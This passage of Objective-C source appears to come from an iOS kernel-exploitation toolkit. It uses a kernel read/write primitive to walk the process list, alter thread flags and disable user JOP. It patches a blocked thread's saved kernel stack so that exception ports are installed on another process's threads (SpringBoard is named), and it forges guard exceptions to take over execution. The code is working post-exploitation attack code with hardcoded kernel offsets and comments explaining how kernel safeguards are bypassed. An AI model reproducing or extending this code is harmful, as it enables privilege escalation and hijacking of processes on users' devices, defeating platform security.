// and makes the value acceptable.  This is a direct max store (no transient
// zero), so a rejected write leaves the thread untouched.
static BOOL rc_target_disable_user_jop(uint64_t thread)
{
    if (!rc_kptr_ok(thread)) return NO;
    uint64_t q = 0;
    if (!rc_read_safe(thread + RC_THREAD_MACHINE_FLAGS, &q, 8)) {
        NSLog(@"[rc] jop: flags read failed thread=%#llx", thread);
        return NO;
    }
    uint32_t flags = (uint32_t)q;
    uint32_t pad = (uint32_t)(q >> 32);
    NSLog(@"[rc] jop: thread=%#llx flags=%#x pad=%#x", thread, flags, pad);
    if (flags & RC_ARM_MACHINE_THREAD_DISABLE_USER_JOP) {
        NSLog(@"[rc] jop: already disabled");
        return YES;
    }
    // Build the max target from the observed qword so the store always
    // changes something even if the padding bytes were already nonzero on
    // this build, while still guaranteeing a nonzero high lane.
    uint64_t desired = q | RC_ARM_MACHINE_THREAD_DISABLE_USER_JOP |
        (1ULL << 32);
    int r = krw_kmax64(thread + RC_THREAD_MACHINE_FLAGS, desired);
    uint64_t q2 = 0;
    BOOL readOK = rc_read_safe(thread + RC_THREAD_MACHINE_FLAGS, &q2, 8);
    uint32_t flags2 = (uint32_t)q2;
    BOOL ok = (r == 0) && readOK &&
        (flags2 & RC_ARM_MACHINE_THREAD_DISABLE_USER_JOP);
    NSLog(@"[rc] jop: kmax r=%d flags_now=%#x pad_now=%#x ok=%d", r, flags2,
          readOK ? (uint32_t)(q2 >> 32) : 0, ok);
    return ok;
}

// Clear TH_IN_MACH_EXCEPTION on a thread parked in one of our exception
// sessions.  Without this, the exception reply's thread_set_state_allowed
// takes the cross-task branch (current task is ours, target is SpringBoard),
// emits a fatal kGUARD_EXC_THREAD_SET_STATE guard and kills the target.
// The bit is bit 15 of the uint16_t options at thread+0xc8; the qword there
// also holds wake_active/at_safe_point/sched_saved_run_weight, all of which
// are transient scheduling state of a thread blocked on a port.
//
// H14/A15 write constraints (devlogs9/krw-probe.txt): small values (< ~0x2d800,
// including 0) do not land through kwrite64_exact (direct exact6 branch is a
// no-op for them), while krw_kmax64 is a true 64-bit unsigned max on the ANE
// carrier.  So clear bit 15 without ever writing a small value: with bit 15
// set, q + 0x8000 has the low 15 bits unchanged, bit 15 cleared, and a carry
// of +1 into bit 16 (byte 0xca, wake_active bool, which the kernel's dispatch
// path rewrites to FALSE on its own).  The whole-qword unsigned max keeps the
// low 15 option bits and everything above intact.  Only bit 15 matters for
// thread_set_state_allowed; verify it read back clear.
static BOOL rc_target_clear_in_mach_exception(uint64_t thread)
{
    if (!rc_kptr_ok(thread)) return NO;
    for (int attempt = 0; attempt < 3; attempt++) {
        uint64_t q = 0;
        if (!rc_read_safe(thread + RC_THREAD_OPTIONS, &q, 8)) {
            NSLog(@"[rc] tss: options read failed thread=%#llx", thread);
            return NO;
        }
        if (!(q & RC_TH_IN_MACH_EXCEPTION)) {
            if (attempt > 0)
                NSLog(@"[rc] tss: options %#llx cleared try=%d", q, attempt);
            return YES;
        }
        uint64_t nq = q + (uint64_t)RC_TH_IN_MACH_EXCEPTION;
        int r = krw_kmax64(thread + RC_THREAD_OPTIONS, nq);
        uint64_t q2 = 0;
        BOOL read2 = rc_read_safe(thread + RC_THREAD_OPTIONS, &q2, 8);
        BOOL ok = read2 && !(q2 & RC_TH_IN_MACH_EXCEPTION);
        NSLog(@"[rc] tss: options %#llx kmax(nq=%#llx) r=%d -> %#llx ok=%d "
              "try=%d", q, nq, r, q2, ok, attempt);
        if (ok) return YES;
        usleep(2000);
    }
    return NO;
}

// Trusted-provenance reads (the pointer comes from a validated kobject or
// thread struct): plain kread after the canonical range check, no page-table
// walk.  kvtophys-gated reads are reserved for untrusted pointers.
static uint64_t rc64_fast(uint64_t va)
{
    if (!rc_kptr_ok(va)) return 0;
    return kread64(va);
}

static uint64_t rc_tro_of(uint64_t thread)
{
    if (!rc_kptr_ok(thread)) return 0;
    uint64_t tro = rc64_fast(thread + RC_THREAD_T_TRO);
    if (!rc_kptr_ok(tro)) return 0;
    if (rc64_fast(tro) != thread) return 0;
    return tro;
}

// Resolve a thread port name in our own task to its kernel thread struct.
static uint64_t rc_thread_by_port(mach_port_t port)
{
    uint64_t thr = task_get_ipc_port_kobject(task_self(), port);
    return rc_tro_of(thr) ? thr : 0;
}

// Compare a process name through the acknowledged bulk cache, whose copyout
// window is only 16 bytes.  p_comm sits at 0x55c, so the aligned window at
// 0x550 carries just the first four characters: most processes are rejected
// after that one window, and only a prefix match spends the second window.
// Returns 1 = match, 0 = different name, -1 = the window read failed.
static int rc_proc_comm_check(uint64_t proc, const char *name)
{
    const size_t off = RC_PROC_NAME & 0xF;         // 0xc
    const size_t firstAvail = 16 - off;            // 4
    size_t nlen = strlen(name);
    if (nlen == 0) return 0;
    if (nlen > firstAvail + 16) {                  // cannot be a p_comm
        char buf[24] = {0};
        if (nlen + 1 > sizeof(buf)) return 0;
        if (!rc_read_safe(proc + RC_PROC_NAME, buf, nlen + 1)) return -1;
        return strncmp(buf, name, nlen) == 0;
    }
    const uint64_t window = proc + (RC_PROC_NAME & ~0xFULL);
    char first[16] = {0};
    if (!rc_read_safe(window, first, sizeof(first))) return -1;
    size_t check = nlen < firstAvail ? nlen : firstAvail;
    if (memcmp(first + off, name, check) != 0) return 0;
    if (nlen < firstAvail) return first[off + nlen] == '\0' ? 1 : 0;
    char second[16] = {0};
    if (!rc_read_safe(window + 16, second, sizeof(second))) return -1;
    if (nlen == firstAvail) return second[0] == '\0' ? 1 : 0;
    size_t rest = nlen - firstAvail;
    if (rest > sizeof(second)) return 0;
    if (memcmp(second, name + firstAvail, rest) != 0) return 0;
    if (rest < sizeof(second)) return second[rest] == '\0' ? 1 : 0;
    return 1;
}

static uint64_t rc_proc_by_name_once(const char *name)
{
    uint64_t allproc = ksymbol(allproc);
    if (!allproc) {
        NSLog(@"[rc] proc: allproc symbol missing");
        return 0;
    }
    static BOOL loggedAllproc;
    if (!loggedAllproc) {
        loggedAllproc = YES;
        uint64_t slide = gSystemInfo.kernelConstant.slide;
        NSLog(@"[rc] allproc=%#llx slide=%#llx static_allproc=%#llx",
              allproc, slide, allproc - slide);
    }
    uint64_t cur = kread_ptr(allproc);
    for (int i = 0; cur && i < 2048; i++) {
        int match = -1;
        // Single reads fail transiently (one failed model load used to end
        // the walk after ~50 procs); retry the name and the list pointer a
        // few times before giving up on that particular read.
        for (int t = 0; t < 3 && match < 0; t++) {
            match = rc_proc_comm_check(cur, name);
            if (match < 0) usleep(50000);
        }
        if (match == 1) return cur;
        uint64_t next = 0;
        for (int t = 0; t < 3 && !next; t++) {
            next = kread64(cur);
            if (!next) usleep(50000);
        }
        if (!next || next == cur || next == allproc) break;
        cur = next;
        if ((i & 0x7f) == 0x7f) {
            NSLog(@"[rc] proc: walk %d cur=%#llx", i + 1, cur);
        }
    }
    return 0;
}

static uint64_t rc_proc_by_name(const char *name)
{
    for (int attempt = 0; attempt < 3; attempt++) {
        uint64_t proc = rc_proc_by_name_once(name);
        if (proc) return proc;
        if (attempt < 2) {
            NSLog(@"[rc] proc: %s walk incomplete, retry %d", name, attempt + 1);
            sleep(1);
        }
    }
    return 0;
}

static int rc_task_threads2(uint64_t task, uint64_t *out, int max)
{
    uint64_t head = task + RC_TASK_THREADS;
    uint64_t cur = rc64_fast(head);
    int count = 0;
    for (int i = 0; i < max + 16 && cur && cur != head; i++) {
        if (!rc_kptr_ok(cur)) break;
        uint64_t tro = rc_tro_of(cur);
        if (tro && rc64_fast(tro + RC_TRO_TASK) == task) {
            if (count < max) out[count++] = cur;
        }
        uint64_t next = rc64_fast(cur + RC_THREAD_CHAIN);
        if (next == cur) break;
        cur = next;
    }
    return count;
}

// The blocked syscall thread's kernel saved state.  24B156 keeps
// machine.kstackptr at thread+0x150: the context-switch path does
// `add x2, x0, #0x150; ldr x1, [x2]; autda x1, x2` (modifier 0x6d42<<48)
// and restores x19-x28 from [x1], fp/lr at 0x50/0x58 and sp at [x1+0x60].
// The field is written on the first switch-in, so it reads zero while the
// pthread is still suspended; it must be sampled after the syscall thread
// has entered the kernel and blocked.  The stored value is PAC-signed and
// the kernel VA space is 39-bit, so rc_unpac_ptr recovers it exactly.
static uint64_t rc_stack_saved_state(uint64_t thread)
{
    if (!rc_kptr_ok(thread)) return 0;
    uint64_t rawv = 0;
    for (int attempt = 0; attempt < 80; attempt++) {
        rawv = rc64_fast(thread + 0x150);
        if (rawv) break;
        usleep(25000);
    }
    uint64_t unp = rc_unpac_ptr(rawv);
    NSLog(@"[rc] install: kstackptr raw=%#llx unp=%#llx off=%#x", rawv, unp,
          (uint32_t)(unp & 0x3fff));
    if (!unp || (unp & 7)) return 0;
    uint64_t top = unp >> 32;
    if (top < 0xffffff80 || top > 0xfffffff0) return 0;
    return unp;
}

// thread_set_exception_ports_internal (24A435: 0xfffffff00a1fe498) fetches
// tro = get_thread_ro(thread) into x27 at 0xa1fe54c before the lck_mtx_lock
// casa at 0xa1fe55c and keeps it across the blocking slow-path call
// (0xa1fe5b0: bl lck_mtx_lock_slow 0xfffffff00a20602c); the post-lock code
// at 0xa1fe5b4+ loads [x27,#0x30] (tro_exc_actions).  struct
// arm_kernel_saved_state stores x19..x28 at offsets 0x00..0x48, so the
// blocked thread's tro local is exactly the qword at kstackptr+0x40.
// Overwrite that one slot: the wake-up restores x27 from it and the syscall
// installs our action on the target's thread_ro.  One 8-byte store; no
// kernel-stack read is performed (bulk-reading a stack page wedges the
// transport).
// lck_mtx_lock_slow (0xfffffff00a20602c) saves the incoming x27 (the tro
// pointer) at [sp+0x18] (stp x28,x27,[sp,#0x10]) and then reuses x27 as
// scratch, so the register slot in the context-saved state carries the
// callee's value, not tro.  The frame is found by its saved return address;
// with fp = sp+0x60 the spill sits at fp-0x48.
#define RC_LR_AFTER_MTX_LOCK 0xfffffff00a1fe5b4ULL
#define RC_MTX_X27_SPILL_FROM_FP (-0x48)

static uint64_t rc_find_spilled_tro(uint64_t kstack)
{
    uint64_t fp = rc64_safe(kstack + 0x50);
    uint64_t sp = rc64_safe(kstack + 0x60);
    uint64_t slide = gSystemInfo.kernelConstant.slide;
    uint64_t wantLr = RC_LR_AFTER_MTX_LOCK + slide;
    NSLog(@"[rc] install: saved fp=%#llx sp=%#llx slide=%#llx wantLr=%#llx",
          fp, sp, slide, wantLr);
    for (int i = 0; i < 20; i++) {
        if (!rc_kptr_ok(fp) || fp <= sp || fp >= kstack) break;
        uint64_t lr = rc_unpac_ptr(rc64_safe(fp + 8));
        uint64_t prev = rc_unpac_ptr(rc64_safe(fp));
        if (!(i & 3) || lr == wantLr) {
            NSLog(@"[rc] install: frame %d fp=%#llx lr=%#llx", i, fp, lr);
        }
        if (lr == wantLr) {
            return fp + RC_MTX_X27_SPILL_FROM_FP;
        }
        fp = prev;
    }
    return 0;
}

static BOOL rc_patch_slot(uint64_t slot, uint64_t dummyTro, uint64_t targetTro)
{
    NSLog(@"[rc] install: patch slot=%#llx old=%#llx new=%#llx", slot, dummyTro,
          targetTro);
    // Canary: max(slot, dummyTro-1) stores the needle back unchanged, so a
    // successful carrier load proves a stack address is accepted without
    // altering the blocked thread's state.
    int c = krw_kmax64(slot, dummyTro - 1);
    NSLog(@"[rc] install: x27 canary r=%d", c);
    if (c != 0) return NO;
    if (targetTro > dummyTro) {
        int r = krw_kmax64(slot, targetTro);
        NSLog(@"[rc] install: x27 max r=%d", r);
        return r == 0;
    }
    int r = krw_kwrite64_exact(slot, targetTro);
    NSLog(@"[rc] install: x27 exact r=%d", r);
    if (r != 0) {
        // The composed route clears the target first; put the needle back so
        // a released thread never resumes with a null tro.
        int rr = krw_kmax64(slot, dummyTro);
        NSLog(@"[rc] install: x27 restore r=%d", rr);
        return NO;
    }
    return YES;
}

// Read one action entry out of a thread_ro given the actions-array offset.
static BOOL rc_action_read_at(uint64_t tro, uint64_t off, int type,
                              uint64_t *portOut, uint32_t *flavorOut,
                              uint32_t *behaviorOut)
{
    uint64_t actions = rc64_safe(tro + off);
    if (!rc_kptr_ok(actions)) return NO;
    uint64_t ea = actions + RC_EA_STRIDE * type;
    uint64_t portRaw = rc64_safe(ea + RC_EA_PORT);
    if (!portRaw && kvtophys(ea) == 0) return NO;
    *portOut = rc_unpac_ptr(portRaw);
    *flavorOut = rc32_safe(ea + RC_EA_FLAVOR);
    *behaviorOut = rc32_safe(ea + RC_EA_BEHAVIOR);
    return YES;
}

// struct thread_ro gained fields across releases; locate tro_exc_actions by
// finding the qword in 0x30..0x88 whose target looks like the per-thread
// exception action array the kernel just populated (type 1 entry has our
// behavior/flavor and our port).  Verification only: the kernel itself
// always uses its own layout.
static int rc_find_actions_off(uint64_t tro, uint64_t wantPort)
{
    for (uint64_t off = 0x30; off <= 0x88; off += 8) {
        uint64_t arr = rc64_safe(tro + off);
        if (!rc_kptr_ok(arr) || kvtophys(arr) == 0) continue;
        uint64_t port = 0;
        uint32_t flavor = 0, behavior = 0;
        if (!rc_action_read_at(tro, off, RC_EXC_BAD_ACCESS_TYPE, &port,
                               &flavor, &behavior)) continue;
        BOOL portOk = wantPort ? (port == wantPort)
                               : (port != 0 && rc_kptr_ok(port));
        if (flavor == ARM_THREAD_STATE64 && behavior == RC_EXC_BEHAVIOR &&
            portOk) {
            NSLog(@"[rc] verify: actions field at tro+%#llx arr=%#llx "
                  "port=%#llx", off, arr, port);
            return (int)off;
        }
    }
    return -1;
}

static void rc_dump_tro(const char *tag, uint64_t tro)
{
    if (!rc_kptr_ok(tro)) {
        NSLog(@"[rc] dump %s: bad tro %#llx", tag, tro);
        return;
    }
    uint64_t q[12];
    for (int i = 0; i < 12; i++) q[i] = rc64_safe(tro + 0x30 + 8 * i);
    NSLog(@"[rc] dump %s tro=%#llx +30: %#llx %#llx %#llx %#llx %#llx %#llx "
          "%#llx %#llx %#llx %#llx %#llx %#llx", tag, tro, q[0], q[1], q[2],
          q[3], q[4], q[5], q[6], q[7], q[8], q[9], q[10], q[11]);
}

static BOOL rc_verify_actions(uint64_t tro, mach_port_t exPort)
{
    uint64_t want = task_get_ipc_port_object(task_self(), exPort);
    int off = rc_find_actions_off(tro, want);
    if (off < 0) {
        NSLog(@"[rc] verify: no actions field found in tro %#llx (want=%#llx)",
              tro, want);
        return NO;
    }
    BOOL all = YES;
    for (int type = 0; type < 2; type++) {
        int ty = type == 0 ? RC_EXC_BAD_ACCESS_TYPE : RC_EXC_GUARD_TYPE;
        uint64_t port = 0;
        uint32_t flavor = 0, behavior = 0;
        if (!rc_action_read_at(tro, (uint64_t)off, ty, &port, &flavor,
                               &behavior)) {
            NSLog(@"[rc] verify: type %d unreadable", ty);
            all = NO;
            continue;
        }
        NSLog(@"[rc] verify: type=%d port=%#llx want=%#llx flavor=%u "
              "behavior=%#x", ty, port, want, flavor, behavior);
        BOOL portOk = want ? (port == want) : (port != 0 && rc_kptr_ok(port));
        if (!portOk || flavor != ARM_THREAD_STATE64 ||
            behavior != RC_EXC_BEHAVIOR) {
            all = NO;
        }
    }
    return all;
}

// Defined in the Stage A section; used by the installer for list-based
// thread resolution.
static uint64_t rc_list_new_thread(const uint64_t *before, int nb,
                                   uint64_t task, uint64_t exclude);
// Defined in the session section; the installer bootstraps the syscall
// thread through the exception-reply path.
static BOOL rc_wait_exception(mach_port_t port, rc_exception_message *exc,
                              int timeoutMs);
static void rc_reply(rc_exception_message *exc, rc_thread_state64 *state);

// Set when a blocked syscall thread could not be released: further installs
// in this process would corrupt kernel lock state and a process exit while
// the fake-owned mutex still has a waiter can hang the system.
static int g_rcSessionUnsafe = 0;

// Run the trojan install.  Returns YES when the target tro's actions were
// verified to point at exPort.
static BOOL rc_install_actions(uint64_t targetThread, uint64_t targetTro,
                               mach_port_t exPort)
{
    if (g_rcSessionUnsafe) {
        NSLog(@"[rc] install: refusing, previous session left unsafe state");
        return NO;
    }
    uint64_t task = task_self();

    void *dummyFn = dlsym(RTLD_DEFAULT, "getpid");
    void *callFn = dlsym(RTLD_DEFAULT, "thread_set_exception_ports");
    if (!dummyFn || !callFn) return NO;

    // --- resolve the dummy thread (its tro is the needle) ------------------
    pthread_t dummyPt = NULL;
    if (pthread_create_suspended_np(&dummyPt, NULL,
            (void *(*)(void *))dummyFn, NULL) != 0) return NO;
    mach_port_t dummyPort = pthread_mach_thread_np(dummyPt);
    uint64_t dummyThread = rc_thread_by_port(dummyPort);
    if (!dummyThread) {
        NSLog(@"[rc] install: cannot resolve dummy thread");
        return NO;
    }
    uint64_t dummyTro = rc64_fast(dummyThread + RC_THREAD_T_TRO);
    // Diagnostic: prove whether the atomic-max carrier lands a high-half-only
    // change, on the harmless suspended dummy's ast qword.
    {
        uint64_t dq = rc64_safe(dummyThread + RC_THREAD_AST - 4);
        uint64_t dnq = dq | ((uint64_t)RC_AST_MACH_EXCEPTION << 32);
        int tr = krw_kmax64(dummyThread + RC_THREAD_AST - 4, dnq);
        uint64_t db = rc64_safe(dummyThread + RC_THREAD_AST - 4);
        NSLog(@"[rc] astcarrier: q=%#llx r=%d back=%#llx", dq, tr, db);
    }
    // The fake owner is this installer thread (upstream's g_RC_selfThreadCtid):
    // lck_mtx_lock only parks the contended thread on the mutex turnstile when
    // the recorded owner is a *running* thread.  With a suspended owner the
    // waiter stays runnable in the kernel, never saves tro on its stack, and
    // the released syscall completes with the real dummy tro.
    uint64_t selfThread = rc_thread_by_port(mach_thread_self());
    uint32_t ownerCtid = selfThread ? rc32_safe(selfThread + RC_THREAD_CTID) : 0;
    uint64_t mutexQword = rc64_safe(dummyThread + RC_THREAD_MUTEX_DATA);
    uint32_t mutexData = (uint32_t)mutexQword;
    uint32_t mutexTail = (uint32_t)(mutexQword >> 32);
    NSLog(@"[rc] install: dummy=%#llx tro=%#llx self=%#llx ctid=%u "
          "mutex=%#x tail=%#x", dummyThread, dummyTro, selfThread, ownerCtid,
          mutexData, mutexTail);
    if (!dummyTro || !ownerCtid || ownerCtid >= RC_LOCK_RELEASE ||
        mutexData != 0 || mutexTail != 0) {
        NSLog(@"[rc] install: dummy state not usable");
        return NO;
    }

    usleep(250000);

    // --- create the syscall thread; its stack is read after it blocks ------
    pthread_t callPt = NULL;
    if (pthread_create_suspended_np(&callPt, NULL,
            (void *(*)(void *))0x1, NULL) != 0) return NO;
    mach_port_t callPort = pthread_mach_thread_np(callPt);
    uint64_t callThread = rc_thread_by_port(callPort);
    if (!callThread) {
        NSLog(@"[rc] install: cannot resolve call thread");
        return NO;
    }
    NSLog(@"[rc] install: call thread=%#llx (stack read post-block)",
          callThread);
    usleep(250000);

    // --- arm the block: dummy mutex looks owned by our live thread ---------
    int mr = krw_kmax64(dummyThread + RC_THREAD_MUTEX_DATA, (uint64_t)ownerCtid);
    uint32_t mutexNow = rc32_safe(dummyThread + RC_THREAD_MUTEX_DATA);
    NSLog(@"[rc] install: block write r=%d mutex=%#x", mr, mutexNow);
    if (mr != 0 || mutexNow != ownerCtid) return NO;

    // --- bootstrap the syscall thread through the exception-reply path -----
    mach_port_t callMon = rc_create_exception_port();
    kern_return_t setKr = thread_set_exception_ports(callPort,
        EXC_MASK_BAD_ACCESS | EXC_MASK_BAD_INSTRUCTION | EXC_MASK_BREAKPOINT,
        callMon, RC_EXC_BEHAVIOR, ARM_THREAD_STATE64);
    kern_return_t resKr = thread_resume(callPort);
    rc_exception_message bootExc;
    BOOL gotFault = callMon && rc_wait_exception(callMon, &bootExc, 5000);
    NSLog(@"[rc] install: bootstrap set=%#x resume=%#x fault=%d pc=%#llx "
          "sp=%#llx", setKr, resKr, gotFault,
          gotFault ? bootExc.threadState.__pc : 0,
          gotFault ? bootExc.threadState.__sp : 0);
    if (setKr != KERN_SUCCESS || resKr != KERN_SUCCESS || !gotFault) {
        uint64_t rel = RC_LOCK_RELEASE;
        krw_kwritebuf(dummyThread + RC_THREAD_MUTEX_DATA, &rel, 8);
        return NO;
    }
    rc_thread_state64 st = bootExc.threadState;
    st.__pc = (uint64_t)(uintptr_t)callFn;
    st.__lr = RC_FAKE_LR;
    st.__x[0] = dummyPort;
    st.__x[1] = RC_INSTALL_MASK;
    st.__x[2] = exPort;
    st.__x[3] = RC_EXC_BEHAVIOR;
    st.__x[4] = ARM_THREAD_STATE64;
    rc_reply(&bootExc, &st);

    // --- decide whether the syscall thread actually blocked ---------------
    // If the MIG wrapper returns on its own (validation failure or the lock
    // was taken), the thread resumes at RC_FAKE_LR and faults on callMon.
    // A message here means there is no blocked frame to patch.
    usleep(150000);
    rc_exception_message early;
    BOOL earlyFault = callMon && rc_wait_exception(callMon, &early, 400);
    NSLog(@"[rc] install: post-reply fault=%d pc=%#llx lr=%#llx", earlyFault,
          earlyFault ? early.threadState.__pc : 0,
          earlyFault ? early.threadState.__lr : 0);

    // --- redirect the tro local (x27) in the blocked thread's saved state --
    // thread_set_exception_ports_internal keeps tro = get_thread_ro(dummy)
    // in x27 across the blocking lck_mtx_lock; struct arm_kernel_saved_state
    // stores x27 at kstackptr+0x40.  Wait until that slot actually holds the
    // needle: if the syscall thread is still spinning before it parks, the
    // saved state is stale and an early patch would be overwritten.  Only
    // 8-byte reads of the stack are used; a 4 KB bulk read wedges the carrier.
    uint64_t kstack = 0;
    uint64_t slot = 0;
    BOOL needle = NO;
    for (int i = 0; i < 10 && !needle; i++) {
        if (i) usleep(200000);
        uint64_t ks = rc_stack_saved_state(callThread);
        if (!ks) continue;
        kstack = ks;
        if (!slot) slot = rc_find_spilled_tro(ks);
        uint64_t reg = rc64_safe(ks + 0x40);
        uint64_t spilled = slot ? rc64_safe(slot) : 0;
        NSLog(@"[rc] install: iter %d kstack=%#llx x27=%#llx slot=%#llx "
              "spill=%#llx", i, ks, reg, slot, spilled);
        if (spilled == dummyTro) {
            needle = YES;
        } else if (reg == dummyTro) {
            slot = ks + 0x40;
            needle = YES;
        }
    }
    BOOL patched = NO;
    if (needle) {
        patched = rc_patch_slot(slot, dummyTro, targetTro);
        NSLog(@"[rc] install: slot after patch=%#llx", rc64_safe(slot));
    } else {
        NSLog(@"[rc] install: needle not on stack, skipping patch");
    }
    NSLog(@"[rc] install: patched=%d", patched);

    // --- release + kick + verify -------------------------------------------
    uint64_t relQword = rc64_safe(dummyThread + RC_THREAD_MUTEX_DATA);
    relQword = (relQword & 0xffffffff00000000ULL) | RC_LOCK_RELEASE;
    int rr = -1;
    uint64_t relNow = 0;
    for (int attempt = 0; attempt < 4; attempt++) {
        rr = krw_kwritebuf(dummyThread + RC_THREAD_MUTEX_DATA, &relQword, 8);
        relNow = rc64_safe(dummyThread + RC_THREAD_MUTEX_DATA);
        if ((relNow & 0xffffffffULL) == RC_LOCK_RELEASE) break;
        usleep(100000);
    }
    kern_return_t kick = KERN_FAILURE;
    if ((relNow & 0xffffffffULL) == RC_LOCK_RELEASE) {
        kick = thread_set_exception_ports(dummyPort, 0, exPort,
            RC_EXC_BEHAVIOR, ARM_THREAD_STATE64);
    } else {
        g_rcSessionUnsafe = 1;
        NSLog(@"[rc] install: release verify failed, skipping kick");
    }
    NSLog(@"[rc] install: release r=%d now=%#llx kick=%#x", rr, relNow, kick);
    if (slot) {
        NSLog(@"[rc] install: slot after kick=%#llx", rc64_safe(slot));
    }

    BOOL installed = NO;
    {
        // One proof read: the kernel stores the actions array pointer at
        // tro+0x30 while installing.  The guard exception that
        // rc_session_start waits for is the real end-to-end proof; keep the
        // transport footprint minimal because model loads are flaky.
        usleep(700000);
        uint64_t actionsPtr = rc64_safe(targetTro + RC_TRO_EXC_ACTIONS);
        installed = rc_kptr_ok(actionsPtr);
        NSLog(@"[rc] install: actions ptr=%#llx installed=%d", actionsPtr,
              installed);
    }
    return installed;
}

// --- guard injection -------------------------------------------------------

static BOOL rc_inject_guard(uint64_t thread, uint64_t task)
{
    uint64_t q = rc64_safe(task + RC_TASK_EXC_GUARD - 4);
    uint32_t guard = (uint32_t)(q >> 32);
    NSLog(@"[rc] guard: task exc_guard=%#x q=%#llx", guard, q);
    if (!(guard & RC_TASK_EXC_GUARD_MP_DELIVER)) {
        // Set MP_DELIVER with an atomic unsigned-max qword store: adding a
        // bit only increases the value, so no transient zero is needed and
        // the neighbouring 32-bit field is preserved exactly.
        uint64_t nq = q | ((uint64_t)RC_TASK_EXC_GUARD_MP_DELIVER << 32);
        int r = krw_kmax64(task + RC_TASK_EXC_GUARD - 4, nq);
        uint32_t now = rc32_safe(task + RC_TASK_EXC_GUARD);
        NSLog(@"[rc] guard: exc_guard set-deliver r=%d now=%#x", r, now);
        if (r != 0 || !(now & RC_TASK_EXC_GUARD_MP_DELIVER)) return NO;
    }

    uint64_t code = ((uint64_t)RC_GUARD_TYPE_MACH_PORT << 61) |
                    ((uint64_t)RC_GUARD_EXC_NON_FATAL << 32) |
                    0x4141;
    // Fill the guard info first, then arm the AST last.  ast (0x424) is the
    // high half of the qword at 0x420; adding the bit only increases the
    // value, so an atomic max stores it without touching the field at 0x420.
    int wc = krw_kwritebuf(thread + RC_THREAD_EXC_CODE, &code, 8);
    int ws = krw_kwritebuf(thread + RC_THREAD_EXC_SUBCODE, &(uint64_t){0}, 8);
    // os_reason (low32) + exception_type (high32).  The H12 max carrier
    // rejects a value whose high plane is zero (the writebuf os_reason write
    // failed with the gate left at OS_REASON_INVALID, so mach_exception_ast
    // silently dropped the guard).  Write both planes nonzero through the
    // max carrier: os_reason=OS_REASON_GUARD, exception_type=EXC_GUARD, the
    // same pair thread_guard_violation uses.
    uint64_t osType = ((uint64_t)RC_EXC_GUARD_TYPE << 32) |
                      (uint64_t)RC_OS_REASON_GUARD;
    int wo = krw_kmax64(thread + RC_THREAD_EXC_OSREASON, osType);
    NSLog(@"[rc] guard: info w=%d/%d/%d reason=%u type=%u code=%#llx sub=%#llx",
          wc, ws, wo, rc32_safe(thread + RC_THREAD_EXC_OSREASON),
          rc32_safe(thread + RC_THREAD_EXC_OSREASON + 4),
          rc64_safe(thread + RC_THREAD_EXC_CODE),
          rc64_safe(thread + RC_THREAD_EXC_SUBCODE));
    // Set AST_MACH_EXCEPTION on the thread and propagate it to the target
    // CPU's pending mask, mirroring ast_propagate (24B156: thread.machine.
    // cpuDatap at thread+0x1b0, cpu_data.cpu_pending_ast at +0x4c,
    // cpu_data.active_thread at +0x30).  Without the CPU kick a userspace-
    // spinning thread never runs ast_taken, so the guard is never delivered.
    // Atomic unsigned-max on the qword below ast / pending_ast: ORing in the
    // high half only ever increases the value, so the carrier stores it
    // without a transient zero of the neighbouring active/ipc_active bits
    // (a forced zero+max there could make exception_deliver drop the guard).
    uint64_t astQ = rc64_safe(thread + RC_THREAD_AST - 4);
    uint64_t astNq = astQ | ((uint64_t)RC_AST_MACH_EXCEPTION << 32);
    // Atomic unsigned-max qword OR: the astcarrier test proved this lands a
    // high-half-only change (q=0x6003000000 -> 0x106003000000) without a
    // transient zero and without a read-back that races the target's own
    // AST consumption (the exact/writebuf route fails verification there).
    int r = krw_kmax64(thread + RC_THREAD_AST - 4, astNq);
    BOOL kicked = NO;
    uint64_t cpuData = 0, pendQ = 0, pendNq = 0;
    uint32_t pending = 0, pendingNew = 0;
    for (int i = 0; i < 20 && !kicked; i++) {
        cpuData = rc64_safe(thread + RC_CPU_DATA_P);
        if (rc_kptr_ok(cpuData) &&
            rc64_safe(cpuData + RC_CPU_ACTIVE_THREAD) == thread) {
            pendQ = rc64_safe(cpuData + RC_CPU_PENDING_AST - 4);
            pending = (uint32_t)(pendQ >> 32);
            pendingNew = pending | RC_AST_MACH_EXCEPTION;
            pendNq = pendQ | ((uint64_t)RC_AST_MACH_EXCEPTION << 32);
            int pr = krw_kmax64(cpuData + RC_CPU_PENDING_AST - 4, pendNq);
            kicked = (pr == 0);
            break;
        }
        usleep(5000);
    }
    (void)pendingNew;
    // The spinning target can consume the AST (and clear it) between the
    // carrier store and this read-back, so the observed ast is not a success
    // condition.  The exception message on our port is.
    uint32_t ast = rc32_safe(thread + RC_THREAD_AST);
    NSLog(@"[rc] guard: ast=%#x r=%d cpu=%#llx active=%#llx pend=%#x kicked=%d "
          "code=%#llx", ast, r, cpuData,
          rc_kptr_ok(cpuData) ? rc64_safe(cpuData + RC_CPU_ACTIVE_THREAD) : 0,
          pending, kicked, code);
    return r == 0;
}

// Control experiment: install the exception action the *normal* way on a
// helper thread of our own task, forge the same guard AST, and see whether
// the guard message arrives.  This isolates the delivery path from the
// trojan install.
static volatile int g_rcCtlSpin = 0;

static void *rc_ctl_thread(void *arg)
{
    (void)arg;
    while (!g_rcCtlSpin) {
        getpid();
        __asm__ __volatile__("yield" ::: "memory");
    }
    return NULL;
}

static void rc_guard_control(void)
{
    pthread_t pt = NULL;
    if (pthread_create(&pt, NULL, rc_ctl_thread, NULL) != 0) return;
    pthread_detach(pt);
    mach_port_t hp = pthread_mach_thread_np(pt);
    usleep(50000);
    uint64_t hthread = rc_thread_by_port(hp);
    uint64_t htro = rc_tro_of(hthread);
    mach_port_t port2 = rc_create_exception_port();
    kern_return_t kr = thread_set_exception_ports(hp,
        EXC_MASK_GUARD | EXC_MASK_BAD_ACCESS, port2, RC_EXC_BEHAVIOR,
        ARM_THREAD_STATE64);
    NSLog(@"[rc] ctl: hthread=%#llx tro=%#llx set=%#x", hthread, htro, kr);
    if (kr == KERN_SUCCESS && hthread) {
        uint64_t task = task_self();
        BOOL inj = rc_inject_guard(hthread, task);
        NSLog(@"[rc] ctl: inject=%d", inj);
        rc_exception_message exc;
        BOOL got = rc_wait_exception(port2, &exc, 3000);
        NSLog(@"[rc] ctl: guard got=%d type=%u pc=%#llx", got,
              got ? exc.exception : 0, got ? exc.threadState.__pc : 0);
        if (got) rc_reply(&exc, &exc.threadState);
    }
    g_rcCtlSpin = 1;
}

// --- exception session -----------------------------------------------------

typedef struct {
    mach_port_t exPort;
    uint64_t thread;
    uint64_t tro;
